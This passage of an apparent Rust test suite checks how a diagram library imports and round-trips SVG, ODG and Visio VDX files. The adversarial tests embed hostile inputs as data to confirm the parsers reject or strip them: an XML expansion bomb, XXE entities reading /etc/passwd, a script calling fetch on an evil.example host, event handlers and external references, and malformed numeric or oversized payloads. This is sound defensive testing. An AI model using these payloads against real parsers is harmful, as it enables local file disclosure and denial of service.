        let mut s1 = Shape::new_rect(1, 1.0, 3.0, 2.5, 1.5);
        s1.style.fill = Some(Fill::Linear {
            stops: vec![
                GradientStop { pos: 0.0, color: Color::rgb(0x25, 0x63, 0xEB) },
                GradientStop { pos: 1.0, color: Color::rgb(0x60, 0xA5, 0xFA) },
            ],
            angle_deg: 45.0,
        });
        s1.style.stroke = Some(Stroke {
            color: Some(Color::rgb(0x11, 0x18, 0x27)),
            width_pt: 2.0,
            dash: DashPattern::Dash,
            cap: LineCap::Round,
            join: LineJoin::Round,
            ..Default::default()
        });
        s1.text = ShapeText::plain("Node Alpha");

        let mut s2 = Shape::new_rect(2, 5.5, 3.0, 2.0, 1.5);
        s2.geoms = vec![GeomSection::unit_ellipse(2.0, 1.5)];
        s2.style.fill = Some(Fill::Radial {
            stops: vec![
                GradientStop { pos: 0.0, color: Color::rgb(0xFF, 0xFF, 0xFF) },
                GradientStop { pos: 1.0, color: Color::rgb(0x16, 0xA3, 0x4A) },
            ],
            cx: 0.5,
            cy: 0.5,
            radius: 0.5,
        });
        s2.style.opacity = Some(0.75);
        s2.text = ShapeText::plain("Node Beta");

        let conn = Shape::new_connector(3, 3.5, 3.75, 5.5, 3.75);
        page.add_shape(s1);
        page.add_shape(s2);
        page.add_shape(conn);
        doc.pages = vec![page];

        let svg_str = write_page_svg(&doc, 0, &StubFonts, &DrawOptions::default());
        let (rt, loaded) = svg::read(svg_str.as_bytes()).map_err(|e| e.to_string())?;
        if (rt.pages[0].width_in - 10.0).abs() > 0.05 || (rt.pages[0].height_in - 6.0).abs() > 0.05 {
            return Err(format!("SVG page size drifted: {} x {}", rt.pages[0].width_in, rt.pages[0].height_in));
        }
        if loaded.shapes < 5 {
            return Err(format!("SVG round-trip expected >= 5 shapes, got {}", loaded.shapes));
        }
        let all_text: String = rt.pages[0].shapes.iter().map(|s| s.text.plain_string()).collect();
        if !all_text.contains("Node Alpha") || !all_text.contains("Node Beta") {
            return Err(format!("SVG text lost in round-trip: {all_text:?}"));
        }
        let has_linear = rt.pages[0].shapes.iter().any(|s| matches!(s.style.fill, Some(Fill::Linear { .. })));
        let has_radial = rt.pages[0].shapes.iter().any(|s| matches!(s.style.fill, Some(Fill::Radial { .. })));
        if !has_linear || !has_radial {
            return Err("SVG linear/radial gradients not preserved in round-trip".into());
        }
        // Native `.odiagram` round-trip must succeed cleanly.
        let native = write_diagram(&rt, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&native).map_err(|e| e.to_string())?;
        Ok(())
    });

    // 25. SVG adversarial: <use> billion-laughs, cycles, depth>16, DTD, <script>/<foreignObject>/external href, NaN/huge coords, truncations
    r.run("svg-adversarial-billion-laughs-dtd-active-nan", || {
        // 1) SVG <use> billion laughs (10^6 exponential expansion > 10_000 cap).
        let mut bomb = String::from(r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><g id="u0"><rect width="1" height="1"/></g>"#);
        for lv in 1..=6 {
            bomb.push_str(&format!(r#"<g id="u{lv}">"#));
            for _ in 0..10 {
                bomb.push_str(&format!(r##"<use href="#u{}"/>"##, lv - 1));
            }
            bomb.push_str("</g>");
        }
        bomb.push_str(r##"</defs><use href="#u6"/></svg>"##);
        if svg::read(bomb.as_bytes()).is_ok() {
            return Err("SVG <use> billion-laughs was accepted".into());
        }

        // 2) Cyclic <use> and >16-deep <use> chain refused.
        let cyc = br##"<svg xmlns="http://www.w3.org/2000/svg"><defs><g id="a"><use href="#b"/></g><g id="b"><use href="#a"/></g></defs><use href="#a"/></svg>"##;
        if svg::read(cyc).is_ok() {
            return Err("cyclic SVG <use> was accepted".into());
        }
        let mut deep = String::from(r#"<svg xmlns="http://www.w3.org/2000/svg"><defs><g id="d0"><rect width="1" height="1"/></g>"#);
        for lv in 1..=20 {
            deep.push_str(&format!(r##"<g id="d{lv}"><use href="#d{}"/></g>"##, lv - 1));
        }
        deep.push_str(r##"</defs><use href="#d20"/></svg>"##);
        if svg::read(deep.as_bytes()).is_ok() {
            return Err("20-deep <use> chain (>16) was accepted".into());
        }

        // 3) XML DTD / XXE refused.
        let dtd = br#"<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>"#;
        if svg::read(dtd).is_ok() {
            return Err("SVG DTD was accepted".into());
        }

        // 4) <script>, <foreignObject>, <filter>, on* handlers, and external href/xlink:href stripped & reported.
        let active = br##"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="100" onload="evil()">
            <script>fetch("https://evil.example")</script>
            <foreignObject x="0" y="0" width="100" height="100"><body xmlns="http://www.w3.org/1999/xhtml">hi</body></foreignObject>
            <defs><filter id="blur"><feGaussianBlur stdDeviation="4"/></filter></defs>
            <use xlink:href="https://evil.example/payload.svg#x"/>
            <image href="file:///etc/passwd" width="50" height="50"/>
            <rect x="10" y="10" width="50" height="30" fill="url(https://evil.example/g.svg#g)" stroke="#000" filter="url(#blur)" onclick="evil()"/>
            <rect x="70" y="10" width="50" height="30" fill="#2563eb"/>
        </svg>"##;
        let (safe_doc, safe_loaded) = svg::read(active).map_err(|e| e.to_string())?;
        if safe_doc.pages[0].shapes.len() != 2 {
            return Err(format!("expected 2 safe rects, got {}", safe_doc.pages[0].shapes.len()));
        }
        let lines = safe_loaded.report.lines();
        for needle in ["<script>", "<foreignObject>", "<filter>", "external", "event handler"] {
            if !lines.iter().any(|l| l.contains(needle)) {
                return Err(format!("missing Report note mentioning '{needle}'"));
            }
        }
        // Must serialize cleanly to `.odiagram`.
        let native = write_diagram(&safe_doc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&native).map_err(|e| e.to_string())?;

        // 5) NaN / Inf / huge coordinates / negative dimensions refused.
        let bad_svgs = [
            r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><rect x="NaN" y="0" width="10" height="10"/></svg>"#,
            r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><rect x="Infinity" y="0" width="10" height="10"/></svg>"#,
            r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><path d="M0 0 L1e308 0"/></svg>"#,
            r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><path d="M0 0 L1e20 0"/></svg>"#,
            r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><circle cx="10" cy="10" r="-5"/></svg>"#,
            r#"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 NaN 100"/>"#,
        ];
        for (i, s) in bad_svgs.iter().enumerate() {
            if svg::read(s.as_bytes()).is_ok() {
                return Err(format!("hostile SVG case {i} was accepted"));
            }
        }

        // 6) Truncation sweep (0 panics).
        let sample = write_page_svg(&build_rich_diagram(), 0, &StubFonts, &DrawOptions::default());
        let sb = sample.as_bytes();
        for cut in (0..sb.len()).step_by(29) {
            let _ = svg::read(&sb[..cut]);
        }
        Ok(())
    });

    // 26. Security-verifier regressions (Must-fix #1–#4, Should-fix #5–#6, Minor #7)
    r.run("odg-svg-security-regressions-must-fix-1-to-6", || {
        // Must-fix #1: oversized mimetype (> 1024 bytes) refused before inflation.
        let big_mt = "A".repeat(4096);
        let min_content = br#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page/></office:drawing></office:body></office:document-content>"#;
        let bad_mt_odg = minimal_pkg(&[("mimetype", big_mt.as_bytes()), ("content.xml", min_content)]);
        if odg::read(&bad_mt_odg).is_ok() {
            return Err("ODG with >1024-byte mimetype was accepted".into());
        }

        // Must-fix #2: corrupt/unrecognized TIFF dropped (never stored raw in doc.media).
        let bad_tiff_content = br#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page><draw:frame svg:x="1cm" svg:y="1cm" svg:width="2cm" svg:height="2cm"><draw:image xlink:href="Pictures/bad.tif"/></draw:frame></draw:page></office:drawing></office:body></office:document-content>"#;
        let bad_tiff_odg = minimal_pkg(&[
            ("mimetype", odg::MIME_ODG.as_bytes()),
            ("content.xml", bad_tiff_content),
            ("Pictures/bad.tif", b"II*\0NOT_A_VALID_TIFF"),
        ]);
        let (doc_bt, loaded_bt) = odg::read(&bad_tiff_odg).map_err(|e| e.to_string())?;
        if !doc_bt.media.is_empty() {
            return Err("invalid TIFF was stored raw in doc.media instead of dropped".into());
        }
        if !loaded_bt.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("missing Kind::Dropped report for invalid TIFF".into());
        }

        // Must-fix #3: subnormal viewBox + stroke-dasharray="0 5" refused (no Inf/NaN).
        let sub_svg = br#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100" viewBox="0 0 1e-320 1e-320"><rect width="1" height="1" stroke="black" stroke-dasharray="0 5"/></svg>"#;
        if svg::read(sub_svg).is_ok() {
            return Err("subnormal SVG viewBox was accepted".into());
        }
        let sub_odg = minimal_pkg(&[(
            "content.xml",
            br#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page><draw:path svg:x="1cm" svg:y="1cm" svg:width="2cm" svg:height="2cm" svg:viewBox="0 0 1e-320 1e-320" svg:d="M0 0 L1 1"/></draw:page></office:drawing></office:body></office:document-content>"#,
        )]);
        if odg::read(&sub_odg).is_ok() {
            return Err("subnormal ODG viewBox was accepted".into());
        }

        // Must-fix #4a: >4,096 distinct <tspan> styles in SVG + external <a> inside <text> -> clean .odiagram round-trip.
        let mut many_tspans = String::from(r#"<svg xmlns="http://www.w3.org/2000/svg" width="400" height="100"><text x="10" y="20"><a href="https://evil.example">link</a>"#);
        for i in 0..4_200 {
            many_tspans.push_str(&format!(r##"<tspan fill="#{:06x}">x</tspan>"##, i & 0xFF_FFFF));
        }
        many_tspans.push_str("</text></svg>");
        let (doc_ts, loaded_ts) = svg::read(many_tspans.as_bytes()).map_err(|e| e.to_string())?;
        if !loaded_ts.report.lines().iter().any(|l| l.starts_with("inert\t") && l.contains("<a>")) {
            return Err("missing Kind::Inert for external <a> inside <text>".into());
        }
        let native_ts = write_diagram(&doc_ts, None).map_err(|e| format!("write_diagram svg tspans: {e}"))?;
        let _ = read_diagram(&native_ts).map_err(|e| format!("read_diagram svg tspans: {e}"))?;

        // Must-fix #4b: >4,096 <text:p> with distinct styles in ODG -> clean .odiagram round-trip.
        let mut many_p_styles = String::from(r#"<?xml version="1.0"?><office:document-styles><office:styles>"#);
        let mut many_p_content = String::from(r#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page><draw:rect svg:x="1cm" svg:y="1cm" svg:width="5cm" svg:height="5cm">"#);
        for i in 0..4_200 {
            many_p_styles.push_str(&format!(r##"<style:style style:name="P{i}" style:family="paragraph"><style:paragraph-properties fo:margin-top="{:.3}pt"/><style:text-properties fo:color="#{:06x}"/></style:style>"##, (i as f64) * 0.01, i & 0xFF_FFFF));
            many_p_content.push_str(&format!(r#"<text:p text:style-name="P{i}">a</text:p>"#));
        }
        many_p_styles.push_str("</office:styles></office:document-styles>");
        many_p_content.push_str("</draw:rect></draw:page></office:drawing></office:body></office:document-content>");
        let (doc_mp, _) = odg::read(&minimal_pkg(&[
            ("styles.xml", many_p_styles.as_bytes()),
            ("content.xml", many_p_content.as_bytes()),
        ])).map_err(|e| e.to_string())?;
        let native_mp = write_diagram(&doc_mp, None).map_err(|e| format!("write_diagram odg >4096 paras: {e}"))?;
        let _ = read_diagram(&native_mp).map_err(|e| format!("read_diagram odg >4096 paras: {e}"))?;

        // Must-fix #4c: >256 KiB via <text:tab/> in ODG refused.
        let mut many_tabs = String::from(r#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page><draw:rect svg:x="1cm" svg:y="1cm" svg:width="5cm" svg:height="5cm"><text:p>"#);
        for _ in 0..70_000 {
            many_tabs.push_str("<text:tab/>");
        }
        many_tabs.push_str("</text:p></draw:rect></draw:page></office:drawing></office:body></office:document-content>");
        if odg::read(&minimal_pkg(&[("content.xml", many_tabs.as_bytes())])).is_ok() {
            return Err("ODG with 70,000 <text:tab/> runs was accepted".into());
        }

        // Should-fix #5 & Minor #7: uppercase URL(...) paint/marker refused with Kind::Inert, and <script> counted once.
        let css_url_svg = br##"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
            <script>x()</script>
            <rect width="20" height="20" fill="URL(https://evil.example/g.svg#g) red" stroke="URL(https://evil.example/s.svg#s)" marker-end="URL(https://evil.example/m.svg#m)"/>
        </svg>"##;
        let (_, loaded_u) = svg::read(css_url_svg).map_err(|e| e.to_string())?;
        let u_lines = loaded_u.report.lines();
        if !u_lines.iter().any(|l| l.starts_with("inert\t1\t") && l.contains("<script>")) {
            return Err(format!("expected <script> counted exactly once, got: {u_lines:?}"));
        }
        if !u_lines.iter().any(|l| l.starts_with("inert\t") && l.contains("paint server")) {
            return Err("missing Kind::Inert for uppercase URL(...) paint server".into());
        }
        if !u_lines.iter().any(|l| l.starts_with("inert\t") && l.contains("marker URL")) {
            return Err("missing Kind::Inert for uppercase URL(...) marker".into());
        }

        // Should-fix #6: u32::MAX glue point does not wrap to 99, and unbounded rotate sum is rejected.
        let gp_odg = minimal_pkg(&[(
            "content.xml",
            br#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page><draw:rect draw:id="r1" svg:x="1cm" svg:y="1cm" svg:width="2cm" svg:height="2cm"/><draw:connector svg:x1="1cm" svg:y1="1cm" svg:x2="5cm" svg:y2="5cm" draw:start-shape="r1" draw:start-glue-point="4294967295"/></draw:page></office:drawing></office:body></office:document-content>"#,
        )]);
        let (doc_gp, _) = odg::read(&gp_odg).map_err(|e| e.to_string())?;
        if doc_gp.pages[0].connects.first().map(|c| c.to_part) != Some(TO_PART_WHOLE_SHAPE) {
            return Err(format!("u32::MAX glue point wrapped: {:?}", doc_gp.pages[0].connects));
        }
        let rot_odg = minimal_pkg(&[(
            "content.xml",
            br#"<?xml version="1.0"?><office:document-content><office:body><office:drawing><draw:page><draw:rect svg:width="2cm" svg:height="2cm" draw:transform="rotate(9000000) rotate(9000000)"/></draw:page></office:drawing></office:body></office:document-content>"#,
        )]);
        if odg::read(&rot_odg).is_ok() {
            return Err("out-of-range ODG rotate sum was accepted".into());
        }
        Ok(())
    });

    // 27. VDX realistic multi-page flowchart + inline base64 PNG/TIFF + connectors + Shape Data + layers -> .odiagram
    r.run("vdx-multipage-flowchart-media-props-layers-to-odiagram", || {
        const PNG_1X1_B64: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADElEQVR42mP8z8AAAAMBAQAY3Y2wAAAAAElFTkSuQmCC";
        // Encode tiny_tiff_2x1() as base64 without external crates.
        let tiff_b64 = encode_b64_test(&tiny_tiff_2x1());
        let vdx_xml = format!(
            r##"<?xml version="1.0" encoding="utf-8"?>
<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core">
  <DocumentProperties><Title>Enterprise Flow VDX</Title></DocumentProperties>
  <Colors>
    <ColorEntry IX="0" RGB="#000000"/>
    <ColorEntry IX="1" RGB="#FFFFFF"/>
    <ColorEntry IX="2" RGB="#2563EB"/>
  </Colors>
  <FaceNames>
    <FaceName ID="1" Name="IBM Plex Sans"/>
    <FaceName ID="2" Name="IBM Plex Mono"/>
  </FaceNames>
  <StyleSheets>
    <StyleSheet ID="1" Name="FlowStyle">
      <Line><LineColor>#1E293B</LineColor><LineWeight>0.02</LineWeight></Line>
      <Fill><FillForegnd>#EFF6FF</FillForegnd><FillPattern>1</FillPattern></Fill>
    </StyleSheet>
  </StyleSheets>
  <Masters>
    <Master ID="10" Name="Process" UniqueID="{{10}}">
      <Shapes>
        <Shape ID="1" Type="Shape"><XForm><Width>2</Width><Height>1</Height></XForm></Shape>
      </Shapes>
    </Master>
  </Masters>
  <Pages>
    <Page ID="1" Name="MainFlow" BackPage="2">
      <PageSheet>
        <PageProps><PageWidth>14</PageWidth><PageHeight>10</PageHeight><PageScale>1</PageScale><DrawingScale>1</DrawingScale></PageProps>
        <PageLayout><RouteStyle>1</RouteStyle><LineJumpCode>1</LineJumpCode><LineJumpStyle>0</LineJumpStyle></PageLayout>
        <Layer IX="0"><Name>Services</Name><Color>#1D4ED8</Color><Visible>1</Visible><Print>1</Print><Active>1</Active><Lock>0</Lock><Snap>1</Snap><Glue>1</Glue></Layer>
        <Layer IX="1"><Name>Links</Name><Color>255</Color><Visible>1</Visible><Print>1</Print><Active>0</Active><Lock>0</Lock><Snap>1</Snap><Glue>1</Glue></Layer>
      </PageSheet>
      <Shapes>
        <Shape ID="1" Name="Ingest" Type="Shape" Master="10" FillStyle="1" LineStyle="1">
          <XForm><PinX>2.5</PinX><PinY>6</PinY><Width>2.2</Width><Height>1.1</Height><LocPinX>1.1</LocPinX><LocPinY>0.55</LocPinY></XForm>
          <Line><LineColor>#1D4ED8</LineColor><LineWeight>0.02</LineWeight></Line>
          <Fill><FillForegnd>#DBEAFE</FillForegnd><FillPattern>1</FillPattern></Fill>
          <TextXForm><TxtPinX>1.1</TxtPinX><TxtPinY>0.55</TxtPinY><TxtWidth>2.2</TxtWidth><TxtHeight>1.1</TxtHeight><TxtLocPinX>1.1</TxtLocPinX><TxtLocPinY>0.55</TxtLocPinY><TxtAngle>0</TxtAngle></TextXForm>
          <TextBlock><VerticalAlign>1</VerticalAlign><TextBkgnd>0</TextBkgnd></TextBlock>
          <LayerMem><LayerMember>0</LayerMember></LayerMem>
          <Char IX="0"><Font>1</Font><Size>0.16666666666666666</Size><Color>#111827</Color><Style>1</Style></Char>
          <Para IX="0"><HorzAlign>1</HorzAlign></Para>
          <Tabs IX="0"><Tab IX="0"><Position>0.5</Position><Alignment>0</Alignment></Tab></Tabs>
          <Field IX="0"><Value F="PAGENUMBER()">1</Value></Field>
          <Geom IX="0">
            <NoFill>0</NoFill><NoLine>0</NoLine>
            <MoveTo IX="1"><X>0</X><Y>0</Y></MoveTo>
            <LineTo IX="2"><X>2.2</X><Y>0</Y></LineTo>
            <ArcTo IX="3"><X>2.2</X><Y>1.1</Y><A>0.1</A></ArcTo>
            <EllipticalArcTo IX="4"><X>1.1</X><Y>1.1</Y><A>1.65</A><B>1.2</B><C>0</C><D>1.5</D></EllipticalArcTo>
            <LineTo IX="5"><X>0</X><Y>1.1</Y></LineTo>
            <LineTo IX="6"><X>0</X><Y>0</Y></LineTo>
          </Geom>
          <Geom IX="1">
            <NoFill>1</NoFill><NoLine>0</NoLine>
            <MoveTo IX="1"><X>0</X><Y>0</Y></MoveTo>
            <PolylineTo IX="2"><X>1</X><Y>0.5</Y><A F="POLYLINE(0,0,0.2,0.1,0.6,0.3)">0</A></PolylineTo>
            <NURBSTo IX="3"><X>2</X><Y>1</Y><A>1</A><B>1</B><C>0</C><D>1</D><E F="NURBS(1,3,0,0,0.4,0.4,0.33,1,0.7,0.8,0.66,1)">0</E></NURBSTo>
            <SplineStart IX="4"><X>0.1</X><Y>0.1</Y><A>0</A><B>0</B><C>0.5</C><D>2</D></SplineStart>
            <SplineKnot IX="5"><X>0.5</X><Y>0.6</Y><A>1</A></SplineKnot>
            <Ellipse IX="6"><X>1.1</X><Y>0.55</Y><A>1.4</A><B>0.55</B><C>1.1</C><D>0.75</D></Ellipse>
            <InfiniteLine IX="7"><X>0</X><Y>0</Y><A>1</A><B>1</B></InfiniteLine>
          </Geom>
          <Connection IX="0"><X>2.2</X><Y>0.55</Y><DirX>1</DirX><DirY>0</DirY><Type>2</Type></Connection>
          <Prop NameU="Cost"><Label>Monthly Cost</Label><Value>450</Value><Type>7</Type><Format>$#,##0</Format></Prop>
          <User NameU="tier"><Value>ingest</Value></User>
          <Hyperlink NameU="Runbook"><Description>Ops</Description><Address>https://ops.example.org</Address><NewWindow>1</NewWindow></Hyperlink>
          <Text><cp IX="0"/><pp IX="0"/>Ingest <tp IX="0"/>Page <fld IX="0">1</fld></Text>
        </Shape>
        <Shape ID="2" Name="LogoPNG" Type="Foreign">
          <XForm><PinX>7</PinX><PinY>6</PinY><Width>1.5</Width><Height>1</Height><LocPinX>0.75</LocPinX><LocPinY>0.5</LocPinY></XForm>
          <ForeignData ForeignType="Bitmap" CompressionType="PNG">{PNG_1X1_B64}</ForeignData>
        </Shape>
        <Shape ID="3" Name="RasterTIFF" Type="Foreign">
          <XForm><PinX>10</PinX><PinY>6</PinY><Width>1.5</Width><Height>1</Height><LocPinX>0.75</LocPinX><LocPinY>0.5</LocPinY></XForm>
          <ForeignData ForeignType="Bitmap" CompressionType="TIFF">{tiff_b64}</ForeignData>
        </Shape>
        <Shape ID="4" Name="Link" Type="Shape">
          <XForm1D><BeginX>3.6</BeginX><BeginY>6</BeginY><EndX>6.25</EndX><EndY>6</EndY></XForm1D>
          <Line><EndArrow>4</EndArrow><LineColor>#334155</LineColor></Line>
          <Misc><ObjType>2</ObjType></Misc>
          <LayerMem><LayerMember>1</LayerMember></LayerMem>
        </Shape>
      </Shapes>
      <Connects>
        <Connect FromSheet="4" FromCell="BeginX" FromPart="9" ToSheet="1" ToCell="Connections.X1" ToPart="100"/>
        <Connect FromSheet="4" FromCell="EndX" FromPart="12" ToSheet="2" ToCell="PinX" ToPart="3"/>
      </Connects>
    </Page>
    <Page ID="2" Name="TitleBlock" Background="1">
      <PageSheet><PageProps><PageWidth>14</PageWidth><PageHeight>10</PageHeight></PageProps></PageSheet>
      <Shapes>
        <Shape ID="50" Name="Border"><XForm><PinX>7</PinX><PinY>5</PinY><Width>13</Width><Height>9</Height><LocPinX>6.5</LocPinX><LocPinY>4.5</LocPinY></XForm></Shape>
      </Shapes>
    </Page>
  </Pages>
</VisioDocument>"##
        );
        let (doc, loaded) = vdx::read(vdx_xml.as_bytes()).map_err(|e| e.to_string())?;
        if loaded.pages != 2 || loaded.masters != 1 || loaded.media != 2 {
            return Err(format!(
                "VDX counts mismatch: pages={} masters={} media={}",
                loaded.pages, loaded.masters, loaded.media
            ));
        }
        if !doc.media.iter().all(|m| m.mime == "image/png" && m.bytes.starts_with(b"\x89PNG\r\n\x1a\n")) {
            return Err("VDX inline PNG and TIFF were not both normalized to PNG".into());
        }
        let p1 = doc.page(1).ok_or("missing VDX page 1")?;
        if p1.back_page != Some(2) || p1.layers.len() != 2 || p1.connects.len() != 2 {
            return Err("VDX page metadata/layers/connects mismatch".into());
        }
        let s1 = p1.shape(1).ok_or("missing VDX shape 1")?;
        if s1.geoms.len() != 2 || s1.geoms[1].rows.len() != 7 || s1.properties.len() != 1 || s1.hyperlinks.len() != 1 {
            return Err("VDX shape geometry/properties/hyperlinks mismatch".into());
        }
        // Native `.odiagram` round-trip and display list build.
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let rt = read_diagram(&native).map_err(|e| e.to_string())?;
        let items = draw_page(&rt, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("VDX converted diagram drew 0 items".into());
        }
        // Also verify Visio 2011 namespace accepted.
        let vdx_2011 = br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2011/1/core"><Pages><Page ID="1" Name="P1"/></Pages></VisioDocument>"#;
        let (d11, _) = vdx::read(vdx_2011).map_err(|e| e.to_string())?;
        if d11.pages.len() != 1 {
            return Err("VDX 2011 namespace page missing".into());
        }
        Ok(())
    });

    // 28. VDX adversarial: DTD/XXE, bad namespace, wrong root element refused
    r.run("vdx-adversarial-dtd-xxe-and-bad-root-refused", || {
        let cases: [&[u8]; 4] = [
            br#"<?xml version="1.0"?><!DOCTYPE VisioDocument [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core">&xxe;</VisioDocument>"#,
            br#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY a "1234567890">]><VisioDocument/>"#,
            br#"<?xml version="1.0"?><VisioDocument xmlns="http://evil.example/ns"/>"#,
            br#"<?xml version="1.0"?><NotAVisioDoc/>"#,
        ];
        for (i, c) in cases.iter().enumerate() {
            if vdx::read(c).is_ok() {
                return Err(format!("VDX hostile case {i} was accepted"));
            }
        }
        Ok(())
    });

    // 29. VDX adversarial: oversized base64 ForeignData (>16 MiB) dropped before decode, >64 MiB file refused
    r.run("vdx-adversarial-oversized-foreign-data-and-64mib-cap", || {
        let mut big = String::from(
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1" Type="Foreign"><ForeignData ForeignType="Bitmap">"#,
        );
        big.push_str(&"AAAA".repeat(5_600_000)); // ~16.8 MiB decoded > MAX_MEDIA_BYTES
        big.push_str("</ForeignData></Shape></Shapes></Page></Pages></VisioDocument>");
        let (doc, loaded) = vdx::read(big.as_bytes()).map_err(|e| e.to_string())?;
        if !doc.media.is_empty() {
            return Err("oversized >16 MiB ForeignData was stored in doc.media".into());
        }
        if !loaded.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("missing Kind::Dropped report for oversized ForeignData".into());
        }
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&native).map_err(|e| e.to_string())?;

        // > 64 MiB input refused before XML parsing.
        let huge = vec![b' '; (64 << 20) + 1];
        if vdx::read(&huge).is_ok() {
            return Err(">64 MiB VDX input was accepted".into());
        }
        Ok(())
    });

    // 30. VDX adversarial: corrupt TIFF, invalid base64, and OLE ForeignData dropped (never stored raw)
    r.run("vdx-adversarial-corrupt-tiff-and-ole-dropped-not-raw", || {
        let bad_tiff_b64 = encode_b64_test(b"II*\0CORRUPT_TIFF_PAYLOAD_12345");
        let ole_b64 = encode_b64_test(b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1FAKEOLE");
        let xml = format!(
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes>
                <Shape ID="1" Type="Foreign"><ForeignData ForeignType="Bitmap" CompressionType="TIFF">{bad_tiff_b64}</ForeignData></Shape>
                <Shape ID="2" Type="Foreign"><ForeignData ForeignType="Bitmap">!!!NOT_BASE64!!!</ForeignData></Shape>
                <Shape ID="3" Type="Foreign"><ForeignData ForeignType="Object">{ole_b64}</ForeignData></Shape>
            </Shapes></Page></Pages></VisioDocument>"#
        );
        let (doc, loaded) = vdx::read(xml.as_bytes()).map_err(|e| e.to_string())?;
        if !doc.media.is_empty() {
            return Err("corrupt TIFF / bad base64 / OLE was stored raw in doc.media".into());
        }
        let lines = loaded.report.lines();
        if !lines.iter().any(|l| l.starts_with("dropped\t")) {
            return Err("missing Kind::Dropped for corrupt TIFF / invalid base64".into());
        }
        if !lines.iter().any(|l| l.starts_with("inert\t") && l.contains("OLE")) {
            return Err("missing Kind::Inert for VDX OLE ForeignData".into());
        }
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&native).map_err(|e| e.to_string())?;
        Ok(())
    });

    // 31. VDX adversarial: cyclic StyleSheets (all 3 channels + >32) & cyclic BackPages broken cleanly
    r.run("vdx-adversarial-cyclic-stylesheets-and-backpages", || {
        let mut xml = String::from(r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><StyleSheets>"#);
        xml.push_str(r#"<StyleSheet ID="1" LineStyle="2" FillStyle="1" TextStyle="2"/>"#);
        xml.push_str(r#"<StyleSheet ID="2" LineStyle="1" FillStyle="2" TextStyle="1"/>"#);
        for i in 10..55 {
            xml.push_str(&format!(r#"<StyleSheet ID="{i}" FillStyle="{}"/>"#, i + 1));
        }
        xml.push_str(r#"</StyleSheets><Pages><Page ID="1" Name="A" Background="1" BackPage="2"/><Page ID="2" Name="B" Background="1" BackPage="1"/><Page ID="3" Name="Self" Background="1" BackPage="3"/></Pages></VisioDocument>"#);
        let (doc, loaded) = vdx::read(xml.as_bytes()).map_err(|e| e.to_string())?;
        if doc.style_sheet(1).and_then(|s| s.line_style).is_some() {
            return Err("VDX cyclic StyleSheet not broken".into());
        }
        if doc.pages.iter().any(|p| p.back_page.is_some()) {
            return Err("VDX cyclic BackPage not broken".into());
        }
        let lines = loaded.report.lines();
        if !lines.iter().any(|l| l.contains("StyleSheet")) || !lines.iter().any(|l| l.contains("BackPage")) {
            return Err("VDX missing Report notes for broken cycles".into());
        }
        Ok(())
    });

    // 32. VDX adversarial: degree-99 NURBS, negative weights, non-monotonic knots, degree-99 SplineStart rejected
    r.run("vdx-adversarial-degree-99-nurbs-and-spline-rejected", || {
        let cases = [
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><Geom IX="0"><MoveTo><X>0</X><Y>0</Y></MoveTo><NURBSTo><X>1</X><Y>1</Y><A>1</A><B>1</B><C>0</C><D>1</D><E F="NURBS(1,99,0,0,0.5,0.5,0.5,1)">0</E></NURBSTo></Geom></Shape></Shapes></Page></Pages></VisioDocument>"#,
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><Geom IX="0"><MoveTo><X>0</X><Y>0</Y></MoveTo><NURBSTo><X>1</X><Y>1</Y><A>1</A><B>-1</B><C>0</C><D>1</D><E F="NURBS(1,3,0,0,0.5,0.5,0.5,1)">0</E></NURBSTo></Geom></Shape></Shapes></Page></Pages></VisioDocument>"#,
            r#"<VisioDocument xmlns="http://schemas.microsoft.com/visio/2003/core"><Pages><Page ID="1"><Shapes><Shape ID="1"><Geom IX="0"><MoveTo><X>0</X><Y>0</Y></MoveTo><NURBSTo><X>1</X><Y>1</Y><A>1</A><B>1</B><C>0.8</C><D>1</D><E F="NURBS(1,3,0,0,0.5,0.5,0.2,1)">0</E></NURBSTo></Geom></Shape></Shapes></Page></Pages></VisioDocument>"#,
